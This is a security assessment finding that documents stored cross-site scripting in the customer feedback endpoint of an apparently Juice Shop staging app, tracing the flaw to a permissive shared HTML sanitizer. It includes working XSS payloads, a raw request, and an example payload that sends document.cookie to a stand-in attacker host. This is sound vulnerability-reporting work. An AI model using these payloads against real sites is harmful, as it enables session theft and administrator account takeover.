# Finding: Stored Cross-Site Scripting in Customer Feedback

**Severity:** High
**CVSS v3.1:** 8.7 (`CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:H/I:H/A:N`)
**CWE:** CWE-79 — Improper Neutralization of Input During Web Page Generation (Cross-Site Scripting)
**Affected endpoint:** `POST /api/Feedbacks`
**Affected component (white-box):** `lib/insecurity.ts` (line 60) → `models/feedback.ts`

## Description

The application exposes a single shared HTML sanitizer, `sanitizeHtml`, in
`lib/insecurity.ts`. The safe default (`sanitizeHtmlLib(html)`) has been replaced
with a permissive configuration that:

- re-adds the `<img>` and `<iframe>` tags to the allow-list,
- allows the event-handler attributes `onerror`, `onload`, and `onclick` on all
  elements, and
- adds `javascript` to the list of allowed URL schemes.

Because this primitive is shared, every field that sanitizes through it inherits
the weakness. The customer feedback write-path (`models/feedback.ts`) persists
the attacker-controlled `comment` value, so active markup is **stored** in the
database and later rendered in other users' browsers — including the
administrator's moderation view, which renders feedback with
`bypassSecurityTrustHtml`.

## Proof of Concept

1. Open the application and navigate to **Customer Feedback** (`/#/contact`).
2. In the **Comment** field, enter the payload below, choose any star rating,
   solve the CAPTCHA, and submit:

   ```html
   <img src=x onerror=alert('XSS-'+document.domain)>
   ```

Request:

```
POST /api/Feedbacks HTTP/1.1
Host: staging.juice-shop.example.com
Content-Type: application/json

{"comment":"<img src=x onerror=alert('XSS-'+document.domain)>","rating":1,"captchaId":0,"captcha":"<solved>"}
```

3. Confirm the payload was stored **unsanitized** (authoritative server-side proof):

   ```bash
   curl -s https://staging.juice-shop.example.com/api/Feedbacks | grep -i onerror
   ```

   Vulnerable response contains:

   ```
   ..."comment":"<img src=\"x\" onerror=\"alert('XSS-'+document.domain)\" />"...
   ```

4. The stored payload executes when the feedback is rendered (e.g. the About Us
   feedback carousel at `/#/about`, and the admin moderation panel).

> A cookie/session-theft escalation is equally storable, e.g.
> `<img src=x onerror="fetch('https://attacker.example/?c='+document.cookie)">`.

## Impact

An attacker can store JavaScript that runs in the browser of every user who
views the affected content, with no further interaction from the attacker. This
enables session/token theft (`document.cookie`, `localStorage.getItem('token')`),
**administrator account takeover** (the moderation view renders feedback as
trusted HTML), exfiltration of any data visible to the victim (orders, PII,
payment details), defacement/phishing, and worm-like propagation to every viewer.

Because `sanitizeHtml` is shared, the same flaw extends beyond feedback to other
write-paths that rely on it (usernames, emails, product descriptions,
last-login IP), broadening the blast radius.
